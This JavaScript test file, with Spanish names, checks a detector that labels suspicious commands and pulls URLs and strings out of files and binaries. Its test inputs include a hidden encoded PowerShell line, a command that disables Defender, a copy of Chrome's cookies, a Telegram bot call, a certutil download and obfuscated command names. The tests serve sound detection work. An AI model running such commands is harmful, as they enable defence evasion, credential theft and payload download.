import assert from 'node:assert/strict'
import { describe, test } from 'node:test'
import { unir } from '../../eval/armarArchivos.js'
import { direccionesEn, leerOrdenes, siguenCerca, sumarDirecciones, textosDelBinario } from './ordenes.js'

const ids = (texto) => leerOrdenes(texto).map((orden) => orden.id)

describe('leerOrdenes', () => {
  test('dice qué intenta hacer, con palabras simples', () => {
    assert.deepEqual(ids('powershell -w hidden -enc aQBlAHgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMA'), ['ejecuta', 'esconde'])
    assert.ok(ids('Set-MpPreference -DisableRealtimeMonitoring $true').includes('defensas'))
    assert.ok(ids('copy "%localappdata%\\Google\\Chrome\\User Data\\Default\\Network\\Cookies"').includes('roba'))
    assert.ok(ids('fetch("https://api.telegram.org/bot123:abc/sendMessage")').includes('bot'))
    assert.ok(ids('certutil -urlcache -f http://example.com/a.exe a.exe').includes('descarga'))
    assert.ok(ids('schtasks /create /tn x /tr y').includes('queda'))
  })

  test('no lo engañan los nombres partidos', () => {
    assert.ok(ids('CreateObject("WScr" & "ipt.Sh" & "ell")').includes('ejecuta'))
    assert.ok(ids('p^o^w^e^r^shell').includes('ejecuta'))
    assert.ok(ids('I`nvoke-W`ebRequest').includes('descarga'))
  })

  test('letras armadas con números', () => {
    assert.ok(ids('Chr(112) & Chr(111) & Chr(119) & Chr(101) & Chr(114)').includes('esconde'))
    assert.ok(ids('$a = -join ([char]112, [char]111)').includes('esconde'))
  })

  test('la clave de Chrome cuenta solo si está cerca de donde se guarda', () => {
    const archivo = 'open("C:\\Users\\Ana\\Local State")'
    assert.ok(ids(`${archivo}; leer("encrypted_key")`).includes('roba'))
    assert.ok(!ids(`${archivo}${' '.repeat(5000)}leer("encrypted_key")`).includes('roba'))
    assert.ok(!ids(`leer("encrypted_key"); ${archivo}`).includes('roba'))
  })

  test('un texto común no tiene órdenes', () => {
    assert.deepEqual(ids('Hola Ana, te paso el resumen de la reunión. La shell de la torta va al horno.'), [])
    assert.deepEqual(ids('const total = precios.reduce((a, b) => a + b, 0)'), [])
  })
})

test('siguenCerca mira la distancia desde el último comienzo', () => {
  const patron = () => /(a)|b/g
  assert.equal(siguenCerca('a..b', patron(), 5), true)
  assert.equal(siguenCerca('a......b', patron(), 5), false)
  assert.equal(siguenCerca('a......a.b', patron(), 5), true)
  assert.equal(siguenCerca('b..a', patron(), 5), false)
  assert.equal(siguenCerca('', patron(), 5), false)
})

test('direccionesEn junta las direcciones y saltea las de los formatos', () => {
  const texto = 'xmlns="http://www.w3.org/2000/svg" ver http://example.com/a.exe, y https://example.org/b). http://example.com/a.exe'
  assert.deepEqual(direccionesEn(texto), ['http://example.com/a.exe', 'https://example.org/b'])
  assert.deepEqual(direccionesEn(null), [])
})

test('direccionesEn no deja pasar un sitio que se parece al de un formato', () => {
  for (const ajena of ['http://schemas.microsoft.com.robo.xyz/a', 'http://www.w3.org.robo.xyz/a', 'http://purl.org@robo.xyz/a']) assert.deepEqual(direccionesEn(ajena), [ajena])
  assert.deepEqual(direccionesEn('http://schemas.microsoft.com/office http://www.w3.org:80/a http://purl.org'), [])
})

test('direccionesEn corta donde termina la dirección', () => {
  assert.deepEqual(direccionesEn('“https://example.com/a” «https://example.com/b» [https://example.com/c] https://example.com/d...'), ['https://example.com/a', 'https://example.com/b', 'https://example.com/c', 'https://example.com/d'])
  assert.deepEqual(direccionesEn('http://[2001:db8::1]/a'), ['http://[2001:db8::1]/a'])
  assert.deepEqual(direccionesEn('https://example.com/a https://example.com/b https://example.com/c', 2), ['https://example.com/a', 'https://example.com/b'])
})

test('sumarDirecciones junta sin repetir y tiene un tope', () => {
  assert.deepEqual([...sumarDirecciones(new Set(['a']), ['b', 'a', 'c'])], ['a', 'b', 'c'])
  assert.equal(sumarDirecciones(new Set(), Array.from({ length: 5000 }, (_, i) => `${i}`)).size, 3001)
})

test('textosDelBinario, si se le pide, lee también las tildes', () => {
  const bytes = unir(Uint8Array.of(1, 2), Uint8Array.of(...[...'Señal'].map((letra) => letra.charCodeAt(0))), Uint8Array.of(0x20, 0x93), 'hola', Uint8Array.of(0x94, 1))
  assert.match(textosDelBinario(bytes, { minimo: 5, conTildes: true }), /Señal “hola”/)
  assert.doesNotMatch(textosDelBinario(bytes, { minimo: 5 }), /Señal/)
})

test('textosDelBinario encuentra texto común y de dos bytes por letra', () => {
  const ancho = Uint8Array.from([...'powershell'].flatMap((letra) => [letra.charCodeAt(0), 0]))
  const leido = textosDelBinario(unir(Uint8Array.of(1, 2, 3), 'cmd.exe /c', Uint8Array.of(0, 0, 0), ancho, Uint8Array.of(0, 9)))
  assert.match(leido, /cmd\.exe \/c/)
  assert.match(leido, /powershell/)
})
